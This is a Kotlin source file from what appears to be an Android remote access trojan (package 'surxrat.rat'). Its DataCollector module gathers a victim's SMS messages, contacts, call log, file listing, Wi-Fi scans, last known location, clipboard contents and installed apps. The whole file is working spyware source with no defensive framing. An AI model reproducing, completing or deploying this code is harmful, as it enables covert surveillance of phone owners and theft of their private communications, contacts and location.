package com.surxrat.rat

import android.content.ClipboardManager
import android.content.Context
import android.location.LocationManager
import android.provider.ContactsContract
import android.provider.Telephony
import java.io.File

object DataCollector {
    fun sms(ctx: Context): String {
        val sb = StringBuilder()
        val c = ctx.contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 200")!!
        while (c.moveToNext()) sb.append(c.getString(c.getColumnIndexOrThrow("address")))
            .append(" | ").append(c.getString(c.getColumnIndexOrThrow("body"))).append("\n")
        c.close(); return sb.toString()
    }
    fun contacts(ctx: Context): String {
        val sb = StringBuilder()
        val c = ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)!!
        while (c.moveToNext()) sb.append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
            .append(" : ").append(c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))).append("\n")
        c.close(); return sb.toString()
    }
    fun callLog(ctx: Context): String {
        val sb = StringBuilder()
        val c = ctx.contentResolver.query(android.provider.CallLog.Calls.CONTENT_URI, null, null, null, "date DESC LIMIT 200")!!
        while (c.moveToNext()) sb.append(c.getString(c.getColumnIndexOrThrow(android.provider.CallLog.Calls.NUMBER)))
            .append(" | ").append(c.getString(c.getColumnIndexOrThrow(android.provider.CallLog.Calls.TYPE))).append("\n")
        c.close(); return sb.toString()
    }
    fun listFiles(root: File = File("/sdcard")): String {
        val sb = StringBuilder()
        root.walkTopDown().take(1000).forEach { sb.append(it.absolutePath).append("\n") }
        return sb.toString()
    }
    fun wifiInfo(ctx: Context): String {
        val wm = ctx.getSystemService(Context.WIFI_SERVICE) as android.net.wifi.WifiManager
        @Suppress("DEPRECATION") val l = wm.scanResults
        val sb = StringBuilder()
        l.forEach { sb.append(it.SSID).append(" | ").append(it.BSSID).append("\n") }
        return sb.toString()
    }
    fun location(ctx: Context): String {
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        val sb = StringBuilder()
        lm.getProviders(true).forEach { p ->
            @Suppress("MissingPermission") val loc = lm.getLastKnownLocation(p)
            if (loc != null) sb.append("$p: ${loc.latitude},${loc.longitude}\n")
        }
        return sb.toString()
    }
    fun clipboard(ctx: Context): String {
        val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
        return cm.primaryClip?.getItemAt(0)?.text?.toString() ?: ""
    }
    fun installedApps(ctx: Context): String {
        val sb = StringBuilder()
        ctx.packageManager.getInstalledPackages(0).forEach { sb.append(it.packageName).append("\n") }
        return sb.toString()
    }
}